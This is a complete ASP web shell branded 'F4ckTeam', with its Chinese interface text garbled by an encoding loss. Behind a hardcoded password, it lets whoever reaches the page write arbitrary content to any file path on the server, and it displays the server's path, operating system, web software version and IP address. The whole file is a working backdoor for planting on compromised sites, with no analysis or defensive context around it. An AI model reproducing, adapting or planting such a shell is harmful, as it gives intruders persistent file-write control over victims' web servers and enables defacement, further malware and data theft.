<html>
<head>
<title>
̳ - F4ckTeam
</title>
</head>
<body bgcolor="black">

<img src="http://i141.photobucket.com/albums/r61/22rockets/HeartBeat.gif">

<%
on error resume next
%>
<%
  if request("pass")="F4ck" then  '޸
  session("pw")="go"
  end if
%>
<%if session("pw")<>"go" then %>
<%="<center><br><form action='' method='post'>"%>
<%="<input name='pass' type='password' size='10'> <input "%><%="type='submit' value='֥鿪'></center>"%>
<%else%>
<%
set fso=server.createobject("scripting.filesystemobject")
path=request("path")
if path<>"" then
data=request("da")
set da=fso.createtextfile(path,true)
da.write data
if err=0 then
%>
<table>
<tr>
<td>
<font color="red"><%="ϲѾɹļд"+path %>
<%else%>
<%="дȥŶȨ޲Ŷ"%></font>
<%
end if
err.clear
end if
da.close
%>
<%set da=nothing%>
<%set fos=nothing%>
<%="<form action='' method=post>"%>
<font color="red">дļ·:<%="<input type=text name=path>"%></font>
<%="<br>"%>
<%="<br>"%>
<font color="#FFFF33">ϵͳϢ</font><br>
<font color="#33FF00"><%="ǰļ·:"&server.mappath(request.servervariables("script_name"))%>
<%="<br>"%>
<%="ϵͳΪ:"&Request.ServerVariables("OS")%>
<%="<br>"%>
<%="WEB汾Ϊ:"&Request.ServerVariables("SERVER_SOFTWARE")%>
<%="<br>"%>
<%="IPΪ:"&Request.ServerVariables("LOCAL_ADDR")%></font>
<%="<br>"%><%="<br>"%>
<font color="#FFFF33">ļݣ</font><%="<br>"%>
<%=""%>
<%="<textarea name=da cols=50 rows=10 width=30></textarea>"%>
<%="<br>"%>
<%="<input type=submit value=ȷд>"%>
<%="</form>"%>
</td>
</tr>
</table>
<font color="#999999">̳ - F4ckTeam<a href="http://team.f4ck.net"><font color="#CCCCCC">̳</font>
<%end if%></body></html>